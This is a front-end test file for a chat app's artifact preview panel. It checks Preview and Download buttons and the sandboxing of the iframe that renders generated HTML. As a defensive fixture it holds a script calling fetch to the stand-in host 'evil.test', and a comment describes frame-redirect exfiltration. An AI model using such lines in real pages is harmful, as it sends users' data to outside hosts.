// What a person can start (the Preview button) and what the frame may do (its sandbox).
import { createElement, type ReactNode } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import { describe, expect, it, vi } from 'vitest'
import { Markdown } from '../markdown/Markdown'
import { ArtifactHost, ArtifactPanel, PageView } from './ArtifactPanel'
import { isPage } from '../messages/FileChip'
import shell from '../../../../index.html?raw'

// the streaming text drips in unless the person asked for reduced motion
vi.stubGlobal('matchMedia', () => ({ matches: true }))

const fence = (lang: string) => '```' + lang + '\n<p>hi</p>\n```'
const inHost = (node: ReactNode) => renderToStaticMarkup(createElement(ArtifactHost, null, node))
const md = (text: string, live = false) => createElement(Markdown, { text, live })

describe('the Preview button', () => {
  it('is on a finished html or svg block', () => {
    expect(inHost(md(fence('html')))).toContain('aria-label="Preview html"')
    expect(inHost(md(fence('svg')))).toContain('aria-label="Preview svg"')
    expect(inHost(md(fence('HTML')))).toContain('aria-label="Preview html"')
  })
  it('is not there while the block is still streaming', () => {
    expect(inHost(md(fence('html'), true))).not.toContain('Preview')
  })
  it('is not on other blocks, or where there is no panel to open', () => {
    expect(inHost(md(fence('python')))).not.toContain('Preview')
    expect(inHost(md(fence('')))).not.toContain('Preview')
    expect(renderToStaticMarkup(md(fence('html')))).not.toContain('Preview')
  })
  it('opens nothing by itself: the panel is closed until it is pressed', () => {
    expect(inHost(md(fence('html')))).not.toContain('artifact-panel')
  })
})

describe('Download .md', () => {
  it('is on a finished markdown block only', () => {
    expect(renderToStaticMarkup(md('```markdown\n# My notes\n\ntext\n```'))).toContain('aria-label="Download My-notes.md"')
    expect(renderToStaticMarkup(md('```markdown\n# My notes\n```', true))).not.toContain('Download')
    expect(renderToStaticMarkup(md(fence('html')))).not.toContain('Download')
  })
})

describe('the frame', () => {
  const page = '<script>fetch("https://evil.test")</script><p>x</p>'
  const frame = (code = page) => /<iframe[^>]*>/.exec(renderToStaticMarkup(createElement(PageView, { shown: { kind: 'html', code } })))![0]

  it('is sandboxed to scripts and dialogs, exactly', () => {
    const f = frame()
    expect(/ sandbox="([^"]*)"/.exec(f)![1]).toBe('allow-scripts allow-modals')
    expect(f).not.toContain('allow-same-origin')
    expect(f).not.toMatch(/\sallow="/) // no camera, microphone, clipboard or location
    expect(f).toContain('referrerPolicy="no-referrer"')
  })
  it('holds the page in srcdoc, with the policy first', () => {
    const f = frame()
    expect(f).toContain('srcDoc="&lt;!doctype html&gt;&lt;meta http-equiv=&quot;Content-Security-Policy&quot;')
    expect(f).not.toContain(' src=') // nothing served from a Kera address
  })
  it('is the only frame, and nothing grants it the page origin', () => {
    const sources = import.meta.glob<string>(['/src/**/*.{ts,tsx}', '!/src/**/*.test.*'], { query: '?raw', import: 'default', eager: true })
    expect(Object.keys(sources).filter((f) => /sandbox=["'{][^>]*allow-same-origin/.test(sources[f]))).toEqual([])
    expect(Object.keys(sources).filter((f) => /\ssandbox=/.test(sources[f]))).toEqual(['/src/features/chat/artifacts/ArtifactPanel.tsx'])
  })
  // The page's own policy cannot stop it sending its frame to an address (location = "https://elsewhere/?d=...").
  // The app's policy can: a frame may only load this app's own addresses (a srcdoc frame is not one).
  it('cannot send itself to an outside address: the app allows frames from itself only', () => {
    expect(/<meta http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(shell)?.[1]).toBe("frame-src 'self'")
  })
  it('draws a picture through <img>, not a frame', () => {
    const h = renderToStaticMarkup(createElement(PageView, { shown: { kind: 'svg', code: '<svg/>' } }))
    expect(h).not.toContain('<iframe')
  })
})

describe('the panel', () => {
  it('has Preview and Code tabs and a way to download', () => {
    const h = renderToStaticMarkup(createElement(ArtifactPanel, { shown: { kind: 'html', code: '<title>Timer</title><p>x</p>' }, onShow: () => {}, onClose: () => {} }))
    expect(h).toContain('role="tablist"')
    expect(h).toMatch(/>Preview<\/button>|Preview<\/button>/)
    expect(h).toContain('Code</button>')
    expect(h).toContain('Download')
    expect(h).toContain('>Timer<')
  })
})

describe('html files', () => {
  it('are told by their extension', () => {
    expect(['report.html', 'a.HTM', 'x.y.html'].map(isPage)).toEqual([true, true, true])
    expect(['report.htm.txt', 'page.xhtml', 'html', 'a.md'].map(isPage)).toEqual([false, false, false, false])
  })
})
